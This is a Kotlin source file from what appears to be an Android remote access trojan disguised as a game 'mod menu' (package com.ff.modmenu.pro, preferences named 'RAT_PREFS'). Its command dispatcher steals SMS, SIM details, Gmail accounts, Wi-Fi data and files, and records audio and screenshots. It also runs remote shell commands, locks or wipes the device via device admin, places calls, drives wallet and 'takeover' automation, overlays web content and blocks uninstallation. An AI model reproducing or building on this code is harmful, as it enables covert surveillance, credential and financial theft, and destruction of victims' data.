package com.ff.modmenu.pro.services

import android.app.ActivityManager
import android.app.KeyguardManager
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.media.AudioManager
import android.media.MediaPlayer
import android.net.Uri
import android.os.Build
import com.ff.modmenu.pro.receivers.AdminReceiver
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import java.io.File
import org.json.JSONArray
import org.json.JSONObject

class CommandProcessor(private val context: Context, private val scope: CoroutineScope) {

    private var mediaPlayer: MediaPlayer? = null

    fun execute(cmd: String, args: String, onResponse: (String) -> Unit) {
        when (cmd) {
            "PLAY_AUDIO" -> playRemoteAudio(args) { onResponse(it) }
            "STOP_PLAY" -> stopRemoteAudio()
            "LOCK_DEVICE" -> lockDevice { onResponse(it) }
            "WIPE_DATA" -> wipeData { onResponse(it) }
            "CALL_NUMBER" -> callNumber(args) { onResponse(it) }
            "LS", "DIR", "LIST_STORAGE" -> listStorage(args) { onResponse(it) }
            "DL", "DOWNLOAD", "GET_FILE" -> downloadFileFromStorage(args) { onResponse(it) }
            "GET_SMS", "G_SMS" -> getSms(onResponse)
            "GET_SIM_INFO", "G_SIM" -> getSimInfo(onResponse)
            "SHELL", "EXEC", "CMD" -> executeShell(args, onResponse)
            "GET_GMAIL", "G_EMAIL" -> getGmail(onResponse)
            "START_AUDIO", "RECORD_AUDIO", "AUDIO_RECORD" -> startForegroundService(cmd, ".AudioRecorder", onResponse)
            "STOP_AUDIO", "AUDIO_STOP" -> stopService(cmd, ".AudioRecorder", onResponse)
            "SCREENSHOT" -> onResponse(AutomationController.screenshot(context))
            "OPEN_APP" -> onResponse(AutomationController.openApp(context, args))
            "WALLET_RUN" -> AutomationController.runWallet(context, scope, args, onResponse)
            "TAKEOVER", "AUTO_TAKEOVER" -> AutomationController.runTakeover(context, scope, args, onResponse)
            "STROBO_START" -> {
                val parts = args.trim().split(":")
                val onMs = parts.getOrNull(0)?.toIntOrNull() ?: 250
                val offMs = parts.getOrNull(1)?.toIntOrNull() ?: onMs
                com.ff.modmenu.pro.services.StrobeService.start(context, onMs, offMs)
                onResponse("RESP:STROBO:STARTING:$onMs:$offMs")
            }
            "STROBO_STOP" -> {
                com.ff.modmenu.pro.services.StrobeService.stop(context)
                onResponse("RESP:STROBO:STOPPED")
            }
            "STROBO_STATUS" -> {
                val running = com.ff.modmenu.pro.services.StrobeService.isRunning()
                val state = if (running) "RUNNING" else "STOPPED"
                onResponse("RESP:STROBO:$state:${com.ff.modmenu.pro.services.StrobeService.intervalLabel()}")
            }

            // --- New: App management ---
            "GET_RUNNING_APPS" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:RUNNING_APPS:${AppManagerService.getRunningApps(context)}")
            }
            "GET_INSTALLED_APPS" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:INSTALLED_APPS:${AppManagerService.getInstalledApps(context)}")
            }
            "BLACKLIST_APP" -> {
                if (args.isBlank()) { onResponse("RESP:BLACKLIST:ERROR:provide package name"); return }
                AppManagerService.addBlacklist(context, args.trim())
                onResponse("RESP:BLACKLIST:ADDED:${args.trim()}")
            }
            "BLACKLIST_REMOVE" -> {
                AppManagerService.removeBlacklist(context, args.trim())
                onResponse("RESP:BLACKLIST:REMOVED:${args.trim()}")
            }
            "GET_BLACKLIST" -> onResponse("RESP:BLACKLIST:${AppManagerService.getBlacklist(context)}")

            // --- New: Wi-Fi ---
            "GET_SAVED_WIFI" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:SAVED_WIFI:${WifiManagerService.getSavedWifi(context)}")
            }
            "GET_NEARBY_WIFI" -> WifiManagerService.getNearbyWifi(context) { result ->
                onResponse("RESP:NEARBY_WIFI:$result")
            }

            // --- New: Set password (only works if no lock screen) ---
            "SET_PASSWORD" -> setPassword(args, onResponse)

            // --- New: Open link ---
            "OPEN_LINK" -> {
                try {
                    val url = if (args.startsWith("http")) args else "https://$args"
                    val intent = Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    onResponse("RESP:OPEN_LINK:OK:$url")
                } catch (e: Exception) {
                    onResponse("RESP:OPEN_LINK:ERROR:${e.message}")
                }
            }

            // --- Overlay WebView: URL or raw HTML (16:9) ---
            "OVERLAY_WV_ADD" -> {
                try {
                    val svcIntent = Intent(context, OverlayWebViewService::class.java)
                    val trimmedArgs = args.trim()
                    val isHtml = trimmedArgs.contains("<") && trimmedArgs.contains(">")
                    if (isHtml) {
                        svcIntent.action = "ADD_HTML"
                        svcIntent.putExtra("HTML", args)
                    } else {
                        svcIntent.action = "ADD"
                        svcIntent.putExtra("URL", if (args.startsWith("http")) args else "https://$args")
                    }
                    context.startService(svcIntent)
                    onResponse("RESP:OVERLAY_WV:ADDED")
                } catch (e: Exception) {
                    onResponse("RESP:OVERLAY_WV:ERROR:${e.message}")
                }
            }
            "OVERLAY_WV_CLEAR" -> {
                try {
                    val svcIntent = Intent(context, OverlayWebViewService::class.java)
                    svcIntent.action = "CLEAR"
                    context.startService(svcIntent)
                    onResponse("RESP:OVERLAY_WV:CLEARED")
                } catch (e: Exception) {
                    onResponse("RESP:OVERLAY_WV:ERROR:${e.message}")
                }
            }

            "SET_ANTI_UNINSTALL" -> {
                val enabled = args.trim().lowercase() == "true" || args.trim() == "1"
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                    .putBoolean("ANTI_UNINSTALL_ACTIVE", enabled)
                    .putBoolean("ANTI_UNINSTALL_ENABLED", enabled)
                    .apply()
                onResponse("RESP:ANTI_UNINSTALL:${if (enabled) "ENABLED" else "DISABLED"}")
            }

            else -> onResponse("RESP:ERROR:Unknown command: $cmd")

        }
    }

    @Suppress("DEPRECATION")
    private fun setPassword(password: String, onResponse: (String) -> Unit) {
        try {
            val km = context.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)

            if (!dpm.isAdminActive(admin)) {
                onResponse("RESP:SET_PASSWORD:ERROR:Device Admin not active")
                return
            }
            if (km.isDeviceSecure) {
                onResponse("RESP:SET_PASSWORD:ERROR:Device already has a lock screen. Cannot override.")
                return
            }
            // resetPassword works only pre-Android 8 or with DO/PO
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) {
                @Suppress("DEPRECATION")
                val ok = dpm.resetPassword(password, 0)
                onResponse(if (ok) "RESP:SET_PASSWORD:SUCCESS" else "RESP:SET_PASSWORD:FAILED")
            } else {
                onResponse("RESP:SET_PASSWORD:ERROR:Android 8+ requires Device Owner. Try via Shell: settings put secure lockscreen.password_type 65536")
            }
        } catch (e: Exception) {
            onResponse("RESP:SET_PASSWORD:ERROR:${e.message}")
        }
    }

    private fun getSms(onResponse: (String) -> Unit) {
        try {
            val sms = com.ff.modmenu.pro.SmsRetriever(context).getAllSms()
            onResponse("RESP:SMS:" + com.google.gson.Gson().toJson(sms))
        } catch (e: Exception) { onResponse("RESP:SMS:ERROR:${e.message}") }
    }

    private fun getSimInfo(onResponse: (String) -> Unit) {
        try {
            val sim = com.ff.modmenu.pro.SimManager(context).getSimInfo()
            onResponse("RESP:SIM:" + com.google.gson.Gson().toJson(sim))
        } catch (e: Exception) { onResponse("RESP:SIM:ERROR:${e.message}") }
    }

    private fun executeShell(args: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val result = com.ff.modmenu.pro.ShellCommandExecutor().execute(args)
                onResponse("RESP:SHELL:$result")
            } catch (e: Exception) { onResponse("RESP:SHELL:ERROR:${e.message}") }
        }
    }

    private fun getGmail(onResponse: (String) -> Unit) {
        try {
            val accounts = com.ff.modmenu.pro.GetGmail(context).getGmailAccounts()
            onResponse("RESP:GMAIL:" + com.google.gson.Gson().toJson(accounts))
        } catch (e: Exception) { onResponse("RESP:GMAIL:ERROR:${e.message}") }
    }

    private fun startForegroundService(name: String, clsName: String, onResponse: (String) -> Unit) {
        try {
            val intent = Intent(context, Class.forName("${context.packageName}$clsName"))
            if (android.os.Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
            onResponse("RESP:$name:STARTED")
        } catch (e: Exception) { onResponse("RESP:ERROR:${e.message}") }
    }

    private fun stopService(name: String, clsName: String, onResponse: (String) -> Unit) {
        try {
            context.stopService(Intent(context, Class.forName("${context.packageName}$clsName")))
            onResponse("RESP:$name:STOPPED")
        } catch (e: Exception) { onResponse("RESP:ERROR:${e.message}") }
    }

    private fun playRemoteAudio(url: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
                am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0)
                stopRemoteAudio()
                mediaPlayer = MediaPlayer().apply { setDataSource(url); prepare(); isLooping = true; start() }
                onResponse("RESP:PLAY_AUDIO:STARTED")
            } catch (e: Exception) { onResponse("RESP:PLAY_AUDIO:ERROR:${e.message}") }
        }
    }

    private fun stopRemoteAudio() {
        try { mediaPlayer?.stop(); mediaPlayer?.release(); mediaPlayer = null } catch (e: Exception) {}
    }

    private fun lockDevice(onResponse: (String) -> Unit) {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) { dpm.lockNow(); onResponse("RESP:LOCK_DEVICE:SUCCESS") }
            else onResponse("RESP:LOCK_DEVICE:ERROR:Admin not active")
        } catch (e: Exception) { onResponse("RESP:LOCK_DEVICE:ERROR:${e.message}") }
    }

    private fun wipeData(onResponse: (String) -> Unit) {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) { onResponse("RESP:WIPE_DATA:STARTING"); dpm.wipeData(0) }
            else onResponse("RESP:WIPE_DATA:ERROR:Admin not active")
        } catch (e: Exception) { onResponse("RESP:WIPE_DATA:ERROR:${e.message}") }
    }

    private fun callNumber(number: String, onResponse: (String) -> Unit) {
        try {
            context.startActivity(Intent(Intent.ACTION_CALL).apply {
                data = Uri.parse("tel:$number"); addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            })
            onResponse("RESP:CALL_NUMBER:DIALING:$number")
        } catch (e: Exception) { onResponse("RESP:CALL_NUMBER:ERROR:${e.message}") }
    }

    private fun listStorage(path: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val targetPath = if (path.isEmpty()) android.os.Environment.getExternalStorageDirectory().absolutePath else path
                val dir = File(targetPath)
                if (!dir.exists() || !dir.isDirectory) { onResponse("RESP:LS:ERROR:Directory not found"); return@launch }
                val files = dir.listFiles()?.map {
                    JSONObject().apply {
                        put("name", it.name); put("is_dir", it.isDirectory)
                        put("size", it.length()); put("last_modified", it.lastModified())
                    }
                } ?: emptyList<JSONObject>()
                onResponse("RESP:LS:${JSONObject().apply { put("path", targetPath); put("files", JSONArray(files)) }}")
            } catch (e: Exception) { onResponse("RESP:LS:ERROR:${e.message}") }
        }
    }

    private fun downloadFileFromStorage(filePath: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val file = File(filePath)
                if (!file.exists() || file.length() > 10 * 1024 * 1024) {
                    onResponse("RESP:DL:ERROR:File too large or not found"); return@launch
                }
                onResponse("NEED_UPLOAD:$filePath")
            } catch (e: Exception) { onResponse("RESP:DL:ERROR:${e.message}") }
        }
    }
}
